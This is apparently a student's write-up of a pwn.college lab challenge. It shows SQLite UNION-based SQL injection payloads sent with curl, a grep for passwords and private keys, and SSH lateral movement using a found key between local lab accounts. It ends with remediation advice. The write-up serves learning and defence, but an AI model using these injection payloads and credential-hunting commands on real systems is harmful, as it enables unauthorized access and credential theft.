# pwn.college — Red Team Dojo: Infiltration Basics (Hack the Bob!)

> **Platform:** pwn.college  
> **Dojo:** Red Team  
> **Challenge:** Infiltration Basics — Hack the Bob!  
> **Category:** Web Exploitation / SQL Injection / Credential Discovery / Lateral Movement  
> **Status:** Completed  
> **Final objective:** Successfully access Bob's account and retrieve the challenge flag.

---

## 1. Overview

The objective of this challenge was to compromise a multi-user Linux environment by investigating its users and services, exploiting a vulnerable web application, recovering credentials, and moving laterally between user accounts.

The investigation involved:

- Linux user enumeration
- Local service discovery
- Flask web application analysis
- SQLite SQL injection
- Database schema enumeration
- Credential extraction
- SSH authentication
- Private key discovery
- Lateral movement between Linux accounts
- Flag identification

The challenge demonstrated how weaknesses in a web application and poor credential storage practices can lead to access to multiple system accounts.

**Environment:** pwn.college Red Team Dojo.

*Sensitive challenge credentials and the final flag have been redacted from this public report.*

---

## 2. Initial reconnaissance

### 2.1 Inspecting challenge files

I started by inspecting the available challenge files:

```bash
ls -la /challenge/
cat /challenge/DESCRIPTION.md
file /challenge/run
cat /challenge/run
```

The challenge instructions introduced several objectives:

1. Enumerate available users.
2. Discover running services.
3. Interact with a service.
4. Investigate Alice's service.
5. Find a way to reach Bob's account.

The instructions also mentioned `run_me`, which became an important clue during post-exploitation enumeration.

### 2.2 Linux user enumeration

I inspected the system's account database:

```bash
cat /etc/passwd
```

The important accounts were:

| Username | UID | Home directory |
|---|---:|---|
| ubuntu / hacker | 1000 | Current challenge account |
| alice | 1001 | `/home/alice` |
| bob | 1002 | `/home/bob` |

This established that the environment contained multiple user accounts and suggested a possible lateral movement objective.

### 2.3 Discovering running services

Next, I inspected listening TCP ports:

```bash
ss -tlnp
```

The relevant services were:

| Port | Service | Purpose |
|---|---|---|
| 2222 | SSH | Alice's SSH service |
| 2223 | SSH | Bob's SSH service |
| 8000 | Flask | Alice's web application |
| 7681 | ttyd | Terminal service |

The Flask application on port 8000 was the first service I investigated.

---

## 3. Web enumeration — Alice's service

### 3.1 Inspecting the application

I used `curl` to inspect the web application:

```bash
curl http://localhost:8000/
```

I also requested its hint endpoint:

```bash
curl http://localhost:8000/hint
```

The hint identified a possible SQL injection vulnerability in:

```text
/user?username=...
```

It also suggested that hidden credentials might be stored in another database table.

### 3.2 Testing for SQL injection

I first submitted a normal username:

```bash
curl -G http://localhost:8000/user \
  --data-urlencode "username=alice"
```

The application returned no matching user.

I then tested an apostrophe:

```bash
curl -G http://localhost:8000/user \
  --data-urlencode "username=alice'"
```

The application returned a SQLite syntax error.

This indicated that the supplied input was likely being inserted into a SQL query without proper parameterization.

**Finding:** The username parameter was vulnerable to SQL injection.

### 3.3 Determining the number of columns

Before using a `UNION SELECT` statement, I needed to identify the number of columns returned by the original query.

I tested:

```bash
curl -G http://localhost:8000/user \
  --data-urlencode "username=alice' ORDER BY 1--"
```

```bash
curl -G http://localhost:8000/user \
  --data-urlencode "username=alice' ORDER BY 2--"
```

```bash
curl -G http://localhost:8000/user \
  --data-urlencode "username=alice' ORDER BY 3--"
```

The first two queries executed without an SQL error, while the third produced an out-of-range error.

Therefore:

**The original query returned two columns.**

This information was necessary to construct a compatible `UNION SELECT`.

### 3.4 Enumerating the SQLite database schema

SQLite stores database schema information in the special table:

```text
sqlite_master
```

I used the following payload to enumerate table names and their SQL definitions:

```bash
curl -G http://localhost:8000/user \
  --data-urlencode "username=x' UNION SELECT name,sql FROM sqlite_master--"
```

The response revealed two relevant tables:

- `users`
- `ssh_creds`

The `ssh_creds` table was particularly interesting because its name suggested that it contained authentication information.

### 3.5 Extracting credentials

After identifying the table, I queried its username and email columns:

```bash
curl -G http://localhost:8000/user \
  --data-urlencode "username=x' UNION SELECT username,email FROM ssh_creds--"
```

The response exposed Alice's SSH password in the `email` field.

I have intentionally redacted the recovered credential from this public report.

**Finding:** Sensitive authentication information was accessible through the SQL injection vulnerability.

---

## 4. Initial foothold — SSH as Alice

With Alice's credentials recovered, I connected to her SSH service.

```bash
ssh alice@localhost -p 2222
```

I supplied the recovered password when prompted.

The authentication succeeded, providing an initial foothold as Alice.

### 4.1 Post-exploitation enumeration

After logging in, I inspected the account:

```bash
whoami
id
pwd
ls -la
```

I also inspected the challenge's `run_me` file:

```bash
cat run_me
```

The file provided additional instructions and suggested:

- Investigating Alice's files.
- Looking for credentials or SSH keys.
- Finding a way to authenticate to Bob's system.

This indicated that the next objective was lateral movement.

---

## 5. Credential discovery — Finding Bob's private key

### 5.1 Searching for SSH keys

I searched Alice's home directory for possible SSH private keys and other authentication files:

```bash
find /home/alice \
  -type f \
  \( -name "id_*" -o -name "*.pem" -o -name "*.key" \) \
  2>/dev/null
```

I also searched text files for interesting references:

```bash
grep -rniE "bob|ssh|BEGIN|password|key" /home/alice/ \
  2>/dev/null | grep -v "Binary"
```

The investigation revealed a private key:

```text
/home/alice/yeah/bob_id_rsa
```

This was an important discovery.

The private key appeared to belong to Bob, meaning Alice's compromised account contained material that could potentially authenticate to another user's SSH service.

**Finding:** Bob's SSH private key was stored inside Alice's home directory.

---

## 6. Lateral movement — SSH as Bob

### 6.1 Preparing the private key

SSH requires private key files to have restrictive permissions.

I copied the discovered key to `/tmp`:

```bash
cp /home/alice/yeah/bob_id_rsa /tmp/bob_key
```

Then restricted its permissions:

```bash
chmod 600 /tmp/bob_key
```

The permission setting ensured that only the file owner could read and write the key.

### 6.2 Connecting to Bob's account

I used the private key to authenticate to Bob's SSH service:

```bash
ssh -i /tmp/bob_key bob@localhost -p 2223
```

The authentication succeeded.

I had successfully moved from Alice's account to Bob's account.

### 6.3 Verifying access

I verified the current identity:

```bash
whoami
id
pwd
```

The output confirmed that the current user was:

```text
bob
```

This demonstrated successful lateral movement.

---

## 7. Flag retrieval

I inspected Bob's home directory:

```bash
ls -la
```

There were multiple files that looked relevant.

I first checked the file named `flag`:

```bash
cat flag
```

However, it contained a decoy value:

```text
pwn.college{uninitialized}
```

I then inspected the other flag file:

```bash
cat flag.txt
```

This contained the actual challenge flag.

**Final flag:** `[REDACTED]`

---

## 8. Complete attack chain

The successful attack followed this sequence:

```text
Initial challenge environment
          |
          v
Enumerate Linux users
          |
          v
Discover listening services
          |
          v
Identify Alice's Flask application
          |
          v
Inspect /hint endpoint
          |
          v
Discover SQL injection
          |
          v
Determine query column count
          |
          v
Enumerate SQLite schema
          |
          v
Discover ssh_creds table
          |
          v
Extract Alice's SSH credentials
          |
          v
SSH login as Alice
          |
          v
Inspect run_me instructions
          |
          v
Search Alice's home directory
          |
          v
Discover Bob's private SSH key
          |
          v
SSH login as Bob
          |
          v
Retrieve the real flag
```

---

## 9. Techniques and tools used

| Tool / Technique | Purpose |
|---|---|
| `ls` | Inspect files and directories |
| `cat` | Read challenge instructions and files |
| `cat /etc/passwd` | Enumerate Linux users |
| `ss -tlnp` | Discover listening services |
| `curl` | Interact with the Flask application |
| SQL injection | Manipulate database queries |
| `ORDER BY` | Determine the original query's column count |
| `UNION SELECT` | Retrieve data from other database tables |
| `sqlite_master` | Enumerate SQLite database schema |
| `grep` | Search for credentials and key references |
| `find` | Locate SSH keys and other files |
| `chmod 600` | Secure private key permissions |
| `ssh` | Authenticate to Alice's and Bob's accounts |

---

## 10. Security weaknesses identified

| Weakness | Security impact | Recommended remediation |
|---|---|---|
| SQL injection | Unauthorized database access | Use parameterized SQL queries |
| Sensitive credentials in database output | Credential disclosure | Restrict access to authentication data |
| Password stored in an exposed field | Account compromise | Store passwords using a suitable password-hashing algorithm |
| Private key accessible to Alice | Lateral movement to Bob | Protect private keys with strict file permissions and account isolation |
| Shared authentication material | Compromise can spread between accounts | Use separate credentials and enforce least privilege |

### Recommended secure coding practice

Instead of constructing SQL queries using string concatenation, applications should use parameterized queries.

For example, with Python SQLite:

```python
cursor.execute(
    "SELECT username, email FROM users WHERE username = ?",
    (username,)
)
```

This prevents user input from being interpreted as SQL syntax.

Private SSH keys should also never be placed in directories accessible to unrelated users.

---

## 11. Key lessons learned

This challenge helped me understand several important Red Team concepts.

### 1. Reconnaissance comes first

Enumerating users and listening services helped identify the available attack surface before attempting exploitation.

### 2. SQL injection can expose more than user records

By enumerating SQLite's schema, I discovered a separate table containing authentication information.

### 3. Determine the column count before using UNION

The `ORDER BY` technique helped identify the number of columns required for a compatible `UNION SELECT`.

### 4. Credential discovery can lead to initial access

The exposed SSH credentials provided access to Alice's account without needing to exploit the SSH service itself.

### 5. Private keys can enable lateral movement

Finding Bob's private key inside Alice's home directory allowed authentication to another account.

### 6. Decoy files require verification

Not every file named `flag` contains the real objective. It is important to investigate the challenge environment carefully.

### 7. Lateral movement is different from privilege escalation

In this challenge, I moved from Alice to Bob. This was lateral movement between accounts, not an escalation to root.

---

## 12. Conclusion

The challenge demonstrated how an attacker can chain multiple weaknesses to move through a Linux environment.

The initial SQL injection exposed sensitive credentials, allowing access to Alice's account. Further enumeration revealed Bob's private SSH key, which enabled lateral movement into Bob's account.

The final objective was completed by retrieving the actual flag from Bob's home directory.

**Challenge result:** Successfully completed.

**Final account:** `bob`

**Final objective:** Achieved.

*This writeup documents my practical investigation and learning process in the pwn.college Red Team Dojo.*
